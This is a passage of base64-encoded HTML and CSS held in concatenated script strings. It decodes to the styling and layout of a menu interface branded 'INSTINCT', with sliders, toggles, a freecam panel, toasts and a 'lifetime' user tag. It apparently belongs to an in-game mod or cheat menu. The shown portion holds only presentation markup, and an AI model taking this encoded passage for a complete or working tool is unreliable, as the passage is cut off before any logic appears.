weDtmb250LXNpemU6MTJweH0KICAud2hvIC51e2ZvbnQtd2VpZ2h0OjYwMDtjb2xvcjojZjJlNmU2fQogIC53aG8gLmV7CiAgICBmb250LXNpemU6OS41cHg7bGV0dGVyLXNwYWNpbmc6LjEwZW07dGV4dC10cmFuc2Zvcm06dXBwZXJjYXNlOwogICAgY29sb3I6I2ZmYjNiMztiYWNrZ3JvdW5kOnJnYmEoMjU1LDAsMCwuMTApO2JvcmRlcjoxcHggc29saWQgIzVjMTQxNDtwYWRkaW5nOjJweCA3cHg7CiAgfQoKICAvKiBicmVhZGNydW1iICovCiAgLmNydW1ic3sKICAgIGRpc3BsYXk6ZmxleDthbGlnbi1pdGVtczpjZW50ZXI7Z2FwOjhweDtmbGV4LXdyYXA6d3JhcDsKICAgIHBhZGRpbmc6OHB4IDE2cHg7Zm9udC1zaXplOjEwcHg7bGV0dGVyLXNwYWNpbmc6LjEzZW07dGV4dC10cmFuc2Zvcm06dXBwZXJjYXNlOwogICAgY29sb3I6dmFyKC0tZGltLTIpO2JhY2tncm91bmQ6IzBhMGEwYztib3JkZXItYm90dG9tOjFweCBzb2xpZCB2YXIoLS1saW5lLXNvZnQpOwogIH0KICAuY3J1bWJzOmVtcHR5e2Rpc3BsYXk6bm9uZX0KICAuY3J1bWJzIC5zZXB7b3BhY2l0eTouNDV9CiAgLmNydW1icyAuaGVyZXtjb2xvcjp2YXIoLS1yZWQtaG90KX0KICAuY3J1bWJzIC5jb3VudHttYXJnaW4tbGVmdDphdXRvO2NvbG9yOnZhcigtLWRpbS0yKTtsZXR0ZXItc3BhY2luZzouMDZlbX0KCiAgLyogY2F0ZWdvcnkgY2hpcHMgKi8KICAudGFic3tkaXNwbGF5OmZsZXg7Z2FwOjZweDtmbGV4LXdyYXA6d3JhcDtwYWRkaW5nOjlweCAxNnB4IDA7YmFja2dyb3VuZDojMGEwYTBjfQogIC50YWJzOmVtcHR5e2Rpc3BsYXk6bm9uZTtwYWRkaW5nOjB9CiAgLmNoaXB7CiAgICBmb250LXNpemU6MTBweDtsZXR0ZXItc3BhY2luZzouMTBlbTt0ZXh0LXRyYW5zZm9ybTp1cHBlcmNhc2U7Y29sb3I6IzhkN2Y3ZjsKICAgIGJhY2tncm91bmQ6IzEyMTIxNTtib3JkZXI6MXB4IHNvbGlkICMyYTE0MTQ7cGFkZGluZzo1cHggOXB4OwogICAgZGlzcGxheTpmbGV4O2FsaWduLWl0ZW1zOmNlbnRlcjtnYXA6N3B4O3RyYW5zaXRpb246YmFja2dyb3VuZCAuMXMgbGluZWFyLGNvbG9yIC4xcyBsaW5lYXIsYm9yZGVyLWNvbG9yIC4xcyBsaW5lYXI7CiAgfQogIC5jaGlwIC5re2ZvbnQtc2l6ZTo4LjVweDtjb2xvcjojNmI1MjUyO2JvcmRlcjoxcHggc29saWQgIzMzMjAxZjtwYWRkaW5nOjAgNHB4O2xpbmUtaGVpZ2h0OjEzcHh9CiAgLmNoaXAub257Y29sb3I6I2ZmZjtiYWNrZ3JvdW5kOnZhcigtLXJlZC1kZWVwKTtib3JkZXItY29sb3I6IzhhMTAxMH0KICAuY2hpcC5vbiAua3tjb2xvcjojZmZiM2IzO2JvcmRlci1jb2xvcjojOGEzMDMwfQoKICAvKiBsaXN0ICovCiAgLmxp" ..
    "c3R7bGlzdC1zdHlsZTpub25lO3BhZGRpbmc6OHB4IDEwcHggNnB4O21heC1oZWlnaHQ6NDA0cHg7b3ZlcmZsb3cteTphdXRvO3Njcm9sbGJhci13aWR0aDp0aGluO3Njcm9sbGJhci1jb2xvcjojNWEwMDAwICMwYTBhMGN9CiAgLmxpc3Q6Oi13ZWJraXQtc2Nyb2xsYmFye3dpZHRoOjZweH0KICAubGlzdDo6LXdlYmtpdC1zY3JvbGxiYXItdHJhY2t7YmFja2dyb3VuZDojMGEwYTBjfQogIC5saXN0Ojotd2Via2l0LXNjcm9sbGJhci10aHVtYntiYWNrZ3JvdW5kOiM1YTAwMDA7Ym9yZGVyOjFweCBzb2xpZCAjN2ExMDEwfQogIC5saXN0Ojotd2Via2l0LXNjcm9sbGJhci10aHVtYjpob3ZlcntiYWNrZ3JvdW5kOiM3YTEwMTB9CgogIC5yb3d7CiAgICBwb3NpdGlvbjpyZWxhdGl2ZTtkaXNwbGF5OmZsZXg7YWxpZ24taXRlbXM6Y2VudGVyO2dhcDoxMXB4OwogICAgaGVpZ2h0OjM4cHg7cGFkZGluZzowIDExcHg7CiAgICBib3JkZXI6MXB4IHNvbGlkIHRyYW5zcGFyZW50OwogICAgYmFja2dyb3VuZDojMTQxNDE3O2NvbG9yOiNkNmQ2ZTA7CiAgICB0cmFuc2l0aW9uOmJhY2tncm91bmQgLjA4cyBsaW5lYXIsYm9yZGVyLWNvbG9yIC4wOHMgbGluZWFyLGNvbG9yIC4wOHMgbGluZWFyOwogIH0KICAucm93Om50aC1jaGlsZChldmVuKXtiYWNrZ3JvdW5kOiMxOTE5MjB9CiAgLnJvdyArIC5yb3d7bWFyZ2luLXRvcDoxcHh9CiAgLnJvdyAuaWN7d2lkdGg6MThweDtoZWlnaHQ6MThweDtmbGV4OjAgMCAxOHB4O2Rpc3BsYXk6Z3JpZDtwbGFjZS1pdGVtczpjZW50ZXI7Y29sb3I6IzZhNWE1YX0KICAucm93IC5pYyBzdmd7d2lkdGg6MTVweDtoZWlnaHQ6MTVweDtmaWxsOmN1cnJlbnRDb2xvcn0KICAucm93IC5sYntmbGV4OjE7bWluLXdpZHRoOjA7Zm9udC1zaXplOjEyLjVweDt3aGl0ZS1zcGFjZTpub3dyYXA7b3ZlcmZsb3c6aGlkZGVuO3RleHQtb3ZlcmZsb3c6ZWxsaXBzaXN9CiAgLnJvdyAucnR7ZGlzcGxheTpmbGV4O2FsaWduLWl0ZW1zOmNlbnRlcjtnYXA6OHB4O2ZsZXg6MCAwIGF1dG99CgogIC5yb3cuc2VsewogICAgYmFja2dyb3VuZDojMmExMDEwO2JvcmRlci1jb2xvcjp2YXIoLS1yZWQpO2NvbG9yOiNmZmY7CiAgICBib3gtc2hhZG93OjAgMCAwIDFweCByZ2JhKDI1NSwwLDAsLjE0KSwwIDAgMThweCByZ2JhKDI1NSwwLDAsLjEwKTsKICB9CiAgLnJvdy5zZWw6OmJlZm9yZXsKICAgIGNvbnRlbnQ6IiI7cG9zaXRpb246YWJzb2x1dGU7bGVmdDotMXB4O3RvcDowO2JvdHRvbTowO3dpZHRoOjJweDsKICAgIGJhY2tncm91bmQ6bGluZWFyLWdyYWRpZW50KDE4MGRlZyx2YXIoLS1yZWQpLCM3YTAwMDApOwogICAgYm94LXNoYWRvdzowIDAgMTBweCByZ2JhKDI1NSwwLDAsLjcpOwogIH0KICAucm93LnNlbCAuaWN7Y29sb3I6dmFyKC0tcmVkLWhvdCl9CiAgLnJvdy5sb2NrZWQgLmxie2NvbG9yOiM1ZjUyNTI7dGV4dC1kZWNvcmF0aW9uOmxpbmUtdGhyb3VnaH0KCiAgLyogZGl2aWRlciAqLwogIC5kaXZpZGVyewogICAgZGlzcGxheTpmbGV4O2FsaWduLWl0ZW1zOmNlbnRlcjtnYXA6OXB4O2hlaWdodDoxNnB4O21hcmdpbjo5cHggMTFweCA0cHg7CiAgICBmb250LXNpemU6OXB4O2xldHRlci1zcGFjaW5nOi4xNmVtO3RleHQtdHJhbnNmb3JtOnVwcGVyY2FzZTtjb2xvcjojN2E1ZjVmOwogIH0KICAuZGl2aWRlcjo6YmVmb3JlLC5kaXZpZGVyOjphZnRlcntjb250ZW50OiIiO2hlaWdodDoxcHg7ZmxleDoxfQogIC5kaXZpZGVyOjpiZWZvcmV7YmFja2dyb3VuZDpsaW5lYXItZ3JhZGllbnQoOTBkZWcsdHJhbnNwYXJlbnQsIzNhMTYxNil9CiAgLmRpdmlkZXI6OmFmdGVye2JhY2tncm91bmQ6bGluZWFyLWdyYWRpZW50KDkwZGVnLCMzYTE2MTYsdHJhbnNwYXJlbnQpfQoKICAvKiB2YWx1ZSBwaWxsICovCiAgLnZhbHsKICAgIGRpc3BsYXk6ZmxleDthbGlnbi1pdGVtczpjZW50ZXI7Z2FwOjdweDttaW4td2lkdGg6OTZweDtqdXN0aWZ5LWNvbnRlbnQ6c3BhY2UtYmV0d2VlbjsKICAgIGJhY2tncm91bmQ6IzBiMGIwZTtib3JkZXI6MXB4IHNvbGlkICMyYTE0MTQ7cGFkZGluZzozcHggOHB4O2ZvbnQtc2l6ZToxMS41cHg7Y29sb3I6I2UyZDZkNjsKICB9CiAgLnZhbCAuYXJ3e2NvbG9yOiM3YTVmNWY7Zm9udC1zaXplOjlweH0KICAudmFsIC50e21heC13aWR0aDoxMjBweDtvdmVyZmxvdzpoaWRkZW47dGV4dC1vdmVyZmxvdzplbGxpcHNpczt3aGl0ZS1zcGFjZTpub3dyYXB9CiAgLnJvdy5zZWwgLnZhbHtib3JkZXItY29sb3I6IzhhMTAxMDtjb2xvcjojZmZmfQog" ..
    "IC5yb3cuc2VsIC52YWwgLmFyd3tjb2xvcjp2YXIoLS1yZWQtaG90KX0KCiAgLyogc2xpZGVyICovCiAgLnNse2Rpc3BsYXk6ZmxleDthbGlnbi1pdGVtczpjZW50ZXI7Z2FwOjlweH0KICAuc2wgLnRyYWNre3Bvc2l0aW9uOnJlbGF0aXZlO3dpZHRoOjExMnB4O2hlaWdodDozcHg7YmFja2dyb3VuZDojMmIyYjMzO2JveC1zaGFkb3c6aW5zZXQgMCAwIDZweCByZ2JhKDI1NSwwLDAsLjI4KX0KICAuc2wgLmZpbGx7cG9zaXRpb246YWJzb2x1dGU7bGVmdDowO3RvcDowO2JvdHRvbTowO2JhY2tncm91bmQ6bGluZWFyLWdyYWRpZW50KDkwZGVnLCM5MDAsI2ZmMmEyYSk7Ym94LXNoYWRvdzowIDAgOHB4IHJnYmEoMjU1LDAsMCwuNSl9CiAgLnNsIC5rbm9ie3Bvc2l0aW9uOmFic29sdXRlO3RvcDo1MCU7d2lkdGg6OXB4O2hlaWdodDoxM3B4O2JhY2tncm91bmQ6I2ZmZjt0cmFuc2Zvcm06dHJhbnNsYXRlKC01MCUsLTUwJSk7Ym94LXNoYWRvdzowIDAgMCAxcHggIzAwMCwwIDAgOHB4IHJnYmEoMjU1LDAsMCwuNSl9CiAgLnNsIC5udW17bWluLXdpZHRoOjM2cHg7dGV4dC1hbGlnbjpyaWdodDtmb250LXNpemU6MTEuNXB4O2ZvbnQtdmFyaWFudC1udW1lcmljOnRhYnVsYXItbnVtcztjb2xvcjojZjBlNGU0fQoKICAvKiB0b2dnbGUgKi8KICAuc3d7CiAgICB3aWR0aDoxM3B4O2hlaWdodDoxM3B4O2ZsZXg6MCAwIDEzcHg7Ym9yZGVyLXJhZGl1czo1MCU7CiAgICBib3JkZXI6MXB4IHNvbGlkICM0YTQxNDE7YmFja2dyb3VuZDp0cmFuc3BhcmVudDsKICAgIHRyYW5zaXRpb246YmFja2dyb3VuZCAuMXMgbGluZWFyLGJvcmRlci1jb2xvciAuMXMgbGluZWFyLGJveC1zaGFkb3cgLjFzIGxpbmVhcjsKICB9CiAgLnN3Lm9ue2JhY2tncm91bmQ6dmFyKC0tcmVkKTtib3JkZXItY29sb3I6dmFyKC0tcmVkKTtib3gtc2hhZG93OjAgMCA5cHggcmdiYSgyNTUsMCwwLC43KSwwIDAgMCAxcHggcmdiYSgyNTUsMCwwLC4yNSl9CgogIC8qIHJ1biBjaGlwICovCiAgLnJ1bnsKICAgIGRpc3BsYXk6ZmxleDthbGlnbi1pdGVtczpjZW50ZXI7Z2FwOjZweDtmb250LXNpemU6OS41cHg7bGV0dGVyLXNwYWNpbmc6LjEyZW07dGV4dC10cmFuc2Zvcm06dXBwZXJjYXNlOwogICAgY29sb3I6I2ZmYjNiMztiYWNrZ3JvdW5kOnJnYmEoMjU1LDAsMCwuMDgpO2JvcmRlcjoxcHggc29saWQgIzVjMTQxNDtwYWRkaW5nOjNweCA4cHg7CiAgfQogIC5ydW4gc3Zne3dpZHRoOjhweDtoZWlnaHQ6OHB4O2ZpbGw6Y3VycmVudENvbG9yfQoKICAuZW1wdHl7cGFkZGluZzozMHB4IDE0cHg7dGV4dC1hbGlnbjpjZW50ZXI7Y29sb3I6dmFyKC0tZGltLTIpO2ZvbnQtc2l6ZToxMS41cHg7bGV0dGVyLXNwYWNpbmc6LjA2ZW19CgogIC8qIGRlc2NyaXB0aW9uIHN0cmlwICovCiAgLmRlc2N7CiAgICBtaW4taGVpZ2h0OjQycHg7ZGlzcGxheTpmbGV4O2FsaWduLWl0ZW1zOmNlbnRlcjtnYXA6MTBweDsKICAgIHBhZGRpbmc6MTBweCAxNnB4O2JvcmRlci10b3A6MXB4IHNvbGlkIHZhcigtLWxpbmUtc29mdCk7CiAgICBiYWNrZ3JvdW5kOiMwYTBhMGM7Zm9udC1zaXplOjExLjVweDtjb2xvcjojOWQ5MDkwO2xpbmUtaGVpZ2h0OjEuNDsKICB9CiAgLmRlc2MgLnRhZ3sKICAgIGZsZXg6MCAwIGF1dG87Zm9udC1zaXplOjguNXB4O2xldHRlci1zcGFjaW5nOi4xNGVtO3RleHQtdHJhbnNmb3JtOnVwcGVyY2FzZTsKICAgIGNvbG9yOiNmZmIzYjM7Ym9yZGVyOjFweCBzb2xpZCAjNWMxNDE0O2JhY2tncm91bmQ6cmdiYSgyNTUsMCwwLC4wOCk7cGFkZGluZzoycHggNnB4OwogIH0KCiAgLyoga2V5IGhpbnRzICovCiAgLmhpbnRzewogICAgZGlzcGxheTpmbGV4O2FsaWduLWl0ZW1zOmNlbnRlcjtnYXA6MTNweDtmbGV4LXdyYXA6d3JhcDsKICAgIHBhZGRpbmc6OHB4IDE2cHg7Ym9yZGVyLXRvcDoxcHggc29saWQgdmFyKC0tbGluZS1zb2Z0KTsKICAgIGJhY2tncm91bmQ6IzA4MDgwYTtmb250LXNpemU6MTBweDtsZXR0ZXItc3BhY2luZzouMDRlbTtjb2xvcjojNWY1MjUyOwogIH0KICAuaGludHMgLmd7ZGlzcGxheTpmbGV4O2FsaWduLWl0ZW1zOmNlbnRlcjtnYXA6NXB4fQogIC5oaW50cyBrYmR7CiAgICBmb250LWZhbWlseTppbmhlcml0O2ZvbnQtc2l6ZTo5cHg7Y29sb3I6I2UwZDBkMDtiYWNrZ3JvdW5kOiMxNTEyMTc7CiAgICBib3JkZXI6MXB4IHNvbGlkICMzMzIwMWY7Ym9yZGVyLWJvdHRvbS1jb2xvcjojMDAwO3BhZGRpbmc6MXB4IDVweDsKICB9CiAgLmhpbnRzIGJ7Zm9udC13ZWlnaHQ6NTAwO2NvbG9yOiM4" ..
    "YjdjN2N9CiAgLmhpbnRzIC5kb3R7d2lkdGg6M3B4O2hlaWdodDozcHg7YmFja2dyb3VuZDojMzMyMDFmO2JvcmRlci1yYWRpdXM6NTAlfQoKICAvKiDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZAgZnJlZWNhbSDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZAgKi8KICAuZnJlZWNhbXsKICAgIHBvc2l0aW9uOmZpeGVkO3RvcDo1MCU7cmlnaHQ6MzJweDt0cmFuc2Zvcm06dHJhbnNsYXRlWSgtNTAlKTsKICAgIHdpZHRoOjMwMHB4O2JhY2tncm91bmQ6bGluZWFyLWdyYWRpZW50KDE4MGRlZywjMTAxMDE0LCMwYTBhMGQpOwogICAgYm9yZGVyOjFweCBzb2xpZCB2YXIoLS1saW5lKTtib3JkZXItcmFkaXVzOnZhcigtLXIpOwogICAgYm94LXNoYWRvdzp2YXIoLS1zaGFkb3cpO3BhZGRpbmc6MTJweDsKICAgIG9wYWNpdHk6MTt0cmFuc2l0aW9uOm9wYWNpdHkgLjE0cyBlYXNlLHRyYW5zZm9ybSAuMTRzIGVhc2U7CiAgfQogIC5mcmVlY2FtLmhpZGRlbntvcGFjaXR5OjA7dHJhbnNmb3JtOnRyYW5zbGF0ZVkoLTUwJSkgdHJhbnNsYXRlWCgxMnB4KTtwb2ludGVyLWV2ZW50czpub25lfQogIC5mcmVlY2FtIC5mdHsKICAgIGRpc3BsYXk6ZmxleDthbGlnbi1pdGVtczpjZW50ZXI7Z2FwOjhweDtwYWRkaW5nOjAgMnB4IDlweDttYXJnaW4tYm90dG9tOjdweDsKICAgIGJvcmRlci1ib3R0b206MXB4IHNvbGlkIHZhcigtLWxpbmUtc29mdCk7CiAgICBmb250LXNpemU6OS41cHg7bGV0dGVyLXNwYWNpbmc6LjE4ZW07dGV4dC10cmFuc2Zvcm06dXBwZXJjYXNlO2NvbG9yOiM4YjdjN2M7CiAgfQogIC5mcmVlY2FtIC5mdCAubGl2ZXt3aWR0aDo2cHg7aGVpZ2h0OjZweDtiYWNrZ3JvdW5kOnZhcigtLXJlZCk7Ym94LXNoYWRvdzowIDAgMTBweCB2YXIoLS1yZWQpfQogIC5mb3B0e2Rpc3BsYXk6ZmxleDthbGlnbi1pdGVtczpjZW50ZXI7Z2FwOjhweDtoZWlnaHQ6MzBweDtwYWRkaW5nOjAgOHB4O2ZvbnQtc2l6ZToxMS41cHg7Y29sb3I6I2NkYzJjMjtib3JkZXI6MXB4IHNvbGlkIHRyYW5zcGFyZW50fQogIC5mb3B0IC5re21hcmdpbi1sZWZ0OmF1dG87Zm9udC1zaXplOjlweDtjb2xvcjojNmI1MjUyfQogIC5mb3B0IC5rIGJ7Y29sb3I6I2ZmYjNiMztiYWNrZ3JvdW5kOnJnYmEoMjU1LDAsMCwuMTApO2JvcmRlcjoxcHggc29saWQgIzVjMTQxNDtwYWRkaW5nOjAgNHB4O2ZvbnQtd2VpZ2h0OjYwMH0KICAuZm9wdC5vbntjb2xvcjojZmZmO2JvcmRlci1jb2xvcjojOGExMDEwO2JhY2tncm91bmQ6IzJhMTAxMH0KCiAgLyog4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQIGtleWJvYXJkIOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkCAqLwogIC5zY3JpbXtwb3NpdGlvbjpmaXhlZDtpbnNldDowO2JhY2tncm91bmQ6cmdiYSg0LDQsNiwuNTUpO2JhY2tkcm9wLWZpbHRlcjpibHVyKDJweCk7b3BhY2l0eToxO3RyYW5zaXRpb246b3BhY2l0eSAuMTRzIGVhc2V9CiAgLnNjcmltLmhpZGRlbntvcGFjaXR5OjA7cG9pbnRlci1ldmVudHM6bm9uZX0KICAua2V5Ym9hcmR7CiAgICBwb3NpdGlvbjpmaXhlZDtsZWZ0OjUwJTt0b3A6NTAlO3RyYW5zZm9ybTp0cmFuc2xhdGUoLTUwJSwtNTAlKTsKICAgIHdpZHRoOjMzMHB4O2JhY2tncm91bmQ6bGluZWFyLWdyYWRpZW50KDE4MGRlZywjMTAxMDE0LCMwYTBhMGQpOwogICAgYm9yZGVyOjFweCBzb2xpZCB2YXIoLS1saW5lKTtib3JkZXItcmFkaXVzOnZhcigtLXIpO2JveC1zaGFkb3c6dmFyKC0tc2hhZG93KTtwYWRkaW5nOjE0cHg7CiAgICBvcGFjaXR5OjE7dHJhbnNpdGlvbjpvcGFjaXR5IC4xNHMgZWFzZSx0cmFuc2Zvcm0gLjE0cyBlYXNlOwogIH0KICAua2V5Ym9hcmQuaGlkZGVue29wYWNpdHk6MDt0cmFuc2Zvcm06dHJhbnNsYXRlKC01MCUsLTQ2JSk7cG9pbnRlci1ldmVudHM6bm9uZX0KICAua2V5Ym9hcmQgLmt0e2ZvbnQtc2l6ZTo5LjVweDtsZXR0ZXItc3BhY2luZzouMThlbTt0ZXh0LXRyYW5zZm9ybTp1cHBlcmNhc2U7Y29sb3I6IzhiN2M3YzttYXJnaW4tYm90dG9tOjhweH0KICAua2V5Ym9hcmQgLmtmewogICAgZGlzcGxheTpmbGV4O2FsaWduLWl0ZW1zOmNlbnRlcjtoZWlnaHQ6MzhweDtwYWRkaW5nOjAgMTBweDsKICAgIGJhY2tncm91bmQ6IzA4MDgwYTtib3JkZXI6MXB4IHNvbGlkICM4YTEwMTA7" ..
    "Ym94LXNoYWRvdzowIDAgMThweCByZ2JhKDI1NSwwLDAsLjE0KSBpbnNldDsKICAgIGZvbnQtc2l6ZToxM3B4O2NvbG9yOiNmZmY7Zm9udC12YXJpYW50LW51bWVyaWM6dGFidWxhci1udW1zOwogIH0KICAua2V5Ym9hcmQgLmtmIC5jYXJldHt3aWR0aDoxLjVweDtoZWlnaHQ6MTZweDtiYWNrZ3JvdW5kOnZhcigtLXJlZCk7bWFyZ2luLWxlZnQ6MnB4O2FuaW1hdGlvbjpibGluayAxLjA1cyBzdGVwcygyLHN0YXJ0KSBpbmZpbml0ZX0KICBAa2V5ZnJhbWVzIGJsaW5rezAlLDQ5JXtvcGFjaXR5OjF9NTAlLDEwMCV7b3BhY2l0eTowfX0KICAua2V5Ym9hcmQgLmtoe21hcmdpbi10b3A6OXB4O2Rpc3BsYXk6ZmxleDtnYXA6MTFweDtmb250LXNpemU6OXB4O2xldHRlci1zcGFjaW5nOi4wNWVtO2NvbG9yOiM2YjUyNTJ9CgogIC8qIOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkCB0b2FzdHMg4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQICovCiAgLnRvYXN0c3twb3NpdGlvbjpmaXhlZDt0b3A6MjJweDtyaWdodDoyMnB4O2Rpc3BsYXk6ZmxleDtmbGV4LWRpcmVjdGlvbjpjb2x1bW47Z2FwOjhweDthbGlnbi1pdGVtczpmbGV4LWVuZH0KICAudG9hc3R7CiAgICBtaW4td2lkdGg6MjMwcHg7bWF4LXdpZHRoOjMyMHB4O2JhY2tncm91bmQ6IzEwMTAxNDtib3JkZXI6MXB4IHNvbGlkICMyYTE0MTQ7CiAgICBib3JkZXItbGVmdDozcHggc29saWQgdmFyKC0tcmVkKTtwYWRkaW5nOjlweCAxMnB4O2JveC1zaGFkb3c6dmFyKC0tc2hhZG93KTsKICAgIGFuaW1hdGlvbjp0aW4gLjE4cyBlYXNlIGJvdGg7cG9zaXRpb246cmVsYXRpdmU7b3ZlcmZsb3c6aGlkZGVuOwogIH0KICAudG9hc3Quc3VjY2Vzc3tib3JkZXItbGVmdC1jb2xvcjp2YXIoLS1vayl9CiAgLnRvYXN0LmVycm9ye2JvcmRlci1sZWZ0LWNvbG9yOiNmZjMzNTV9CiAgLnRvYXN0LmluZm97Ym9yZGVyLWxlZnQtY29sb3I6IzZhYThmZn0KICAudG9hc3QgLnR7Zm9udC1zaXplOjkuNXB4O2xldHRlci1zcGFjaW5nOi4xNGVtO3RleHQtdHJhbnNmb3JtOnVwcGVyY2FzZTtjb2xvcjojZmZmO2ZvbnQtd2VpZ2h0OjcwMDttYXJnaW4tYm90dG9tOjJweH0KICAudG9hc3QgLmR7Zm9udC1zaXplOjExcHg7Y29sb3I6IzlkOTA5MDtsaW5lLWhlaWdodDoxLjM1fQogIC50b2FzdCAuYmFye3Bvc2l0aW9uOmFic29sdXRlO2xlZnQ6MDtib3R0b206MDtoZWlnaHQ6MnB4O2JhY2tncm91bmQ6Y3VycmVudENvbG9yO29wYWNpdHk6LjU7d2lkdGg6MTAwJTt0cmFuc2Zvcm0tb3JpZ2luOmxlZnQ7YW5pbWF0aW9uOnRiYXIgbGluZWFyIGZvcndhcmRzfQogIEBrZXlmcmFtZXMgdGlue2Zyb217b3BhY2l0eTowO3RyYW5zZm9ybTp0cmFuc2xhdGVYKDE0cHgpfXRve29wYWNpdHk6MTt0cmFuc2Zvcm06bm9uZX19CiAgQGtleWZyYW1lcyB0YmFye2Zyb217dHJhbnNmb3JtOnNjYWxlWCgxKX10b3t0cmFuc2Zvcm06c2NhbGVYKDApfX0KCiAgQG1lZGlhIChtYXgtd2lkdGg6MTE4MHB4KXsKICAgIC5tZW51e3dpZHRoOjEwMCU7bWF4LXdpZHRoOjY4MHB4fQogICAgLmZyZWVjYW17cG9zaXRpb246Zml4ZWQ7Ym90dG9tOjE4cHg7cmlnaHQ6MThweDt0b3A6YXV0bzt0cmFuc2Zvcm06bm9uZTttYXgtaGVpZ2h0OjQwdmg7b3ZlcmZsb3c6YXV0b30KICAgIC5mcmVlY2FtLmhpZGRlbnt0cmFuc2Zvcm06dHJhbnNsYXRlWSgxMHB4KX0KICB9Cjwvc3R5bGU+CjwvaGVhZD4KPGJvZHk+CjxkaXYgaWQ9InN0YWdlIj4KICA8c2VjdGlvbiBpZD0ibWVudSIgY2xhc3M9Im1lbnUgaGlkZGVuIiBhcmlhLWxpdmU9InBvbGl0ZSI+CiAgICA8aGVhZGVyIGNsYXNzPSJoZCI+CiAgICAgIDxkaXYgY2xhc3M9ImJyYW5kIj4KICAgICAgICA8c3BhbiBjbGFzcz0ibWFyayI+PHN2ZyB2aWV3Qm94PSIwIDAgMjQgMjQiPjxwYXRoIGQ9Ik0xMyAyIDMgMTRoNmwtMSA4IDExLTEzaC02bDEtN3oiLz48L3N2Zz48L3NwYW4+CiAgICAgICAgPHNwYW4gY2xhc3M9Im5hbWUiPklOU1RJTkNUPC9zcGFuPgogICAgICAgIDxzcGFuIGNsYXNzPSJ2ZXIiIGlkPSJ2ZXIiPmR1aTwvc3Bhbj4KICAgICAgPC9kaXY+CiAgICAgIDxkaXYgY2xhc3M9InNwYWNlciI+PC9kaXY+CiAgICAgIDxkaXYgY2xhc3M9IndobyI+CiAgICAgICAgPHNwYW4gY2xhc3M9InUiIGlkPSJ1bmFtZSI+aW5zdGluY3Q8L3NwYW4+CiAgICAgICAgPHNwYW4gY2xhc3M9ImUiIGlkPSJ1RXhwIj5saWZl" ..
    "dGltZTwvc3Bhbj4KICAgICAgPC9kaXY+CiAgICA8L2hlYWRlcj4KCiAgICA8bmF2IGNsYXNzPSJjcnVtYnMiIGlkPSJjcnVtYnMiPjwvbmF2PgogICAgPG5hdiBjbGFzcz0idGFicyIgaWQ9InRhYnMiPjwvbmF2PgoKICAgIDx1bCBjbGFzcz0ibGlzdCIgaWQ9Imxpc3QiPjwvdWw+CgogICAgPGRpdiBjbGFzcz0iZGVzYyI+CiAgICAgIDxzcGFuIGNsYXNzPSJ0YWciIGlkPSJkZXNjVGFnIj5JTkZPPC9zcGFuPgogICAgICA8c3BhbiBpZD0iZGVzY1R4dCI+U2VsZWN0IGFuIG9wdGlvbi48L3NwYW4+CiAgICA8L2Rpdj4KCiAgICA8Zm9vdGVyIGNsYXNzPSJoaW50cyI+CiAgICAgIDxzcGFuIGNsYXNzPSJnIj48a2JkPkVOVEVSPC9rYmQ+PGI+c2VsZWN0PC9iPjwvc3Bhbj4KICAgICAgPHNwYW4gY2xhc3M9ImRvdCI+PC9zcGFuPgogICAgICA8c3BhbiBjbGFzcz0iZyI+PGtiZD7ihpA8L2tiZD48a2JkPuKGkjwva2JkPjxiPmFkanVzdDwvYj48L3NwYW4+CiAgICAgIDxzcGFuIGNsYXNzPSJkb3QiPjwvc3Bhbj4KICAgICAgPHNwYW4gY2xhc3M9ImciPjxrYmQ+4oaRPC9rYmQ+PGtiZD7ihpM8L2tiZD48Yj5tb3ZlPC9iPjwvc3Bhbj4KICAgICAgPHNwYW4gY2xhc3M9ImRvdCI+PC9zcGFuPgogICAgICA8c3BhbiBjbGFzcz0iZyI+PGtiZD5RPC9rYmQ+PGtiZD5FPC9rYmQ+PGI+Y2F0ZWdvcnk8L2I+PC9zcGFuPgogICAgICA8c3BhbiBjbGFzcz0iZG90Ij48L3NwYW4+CiAgICAgIDxzcGFuIGNsYXNzPSJnIj48a2JkPkJLU1A8L2tiZD48Yj5iYWNrPC9iPjwvc3Bhbj4KICAgIDwvZm9vdGVyPgogIDwvc2VjdGlvbj4KCiAgPGFzaWRlIGlkPSJmcmVlY2FtIiBjbGFzcz0iZnJlZWNhbSBoaWRkZW4iPgogICAgPGRpdiBjbGFzcz0iZnQiPjxzcGFuIGNsYXNzPSJsaXZlIj48L3NwYW4+RnJlZWNhbTwvZGl2PgogICAgPGRpdiBpZD0iZnJlZWNhbU9wdHMiPjwvZGl2PgogIDwvYXNpZGU+CjwvZGl2PgoKPGRpdiBpZD0ic2NyaW0iIGNsYXNzPSJzY3JpbSBoaWRkZW4iPjwvZGl2PgoKPGRpdiBpZD0ia2V5Ym9hcmQiIGNsYXNzPSJrZXlib2FyZCBoaWRkZW4iPgogIDxkaXYgY2xhc3M9Imt0IiBpZD0ia2JUaXRsZSI+SW5wdXQ8L2Rpdj4KICA8ZGl2IGNsYXNzPSJrZiI+PHNwYW4gaWQ9ImtiVmFsdWUiPjwvc3Bhbj48c3BhbiBjbGFzcz0iY2FyZXQiPjwvc3Bhbj48L2Rpdj4KICA8ZGl2IGNsYXNzPSJraCI+PHNwYW4+RU5URVIgY29uZmlybTwvc3Bhbj48c3Bhbj5FU0MgY2FuY2VsPC9zcGFuPjxzcGFuPkJLU1AgZXJhc2U8L3NwYW4+PC9kaXY+CjwvZGl2PgoKPGRpdiBjbGFzcz0idG9hc3RzIiBpZD0idG9hc3RzIj48L2Rpdj4KCjxzY3JpcHQ+CiJ1c2Ugc3RyaWN0IjsKCi8qIOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOK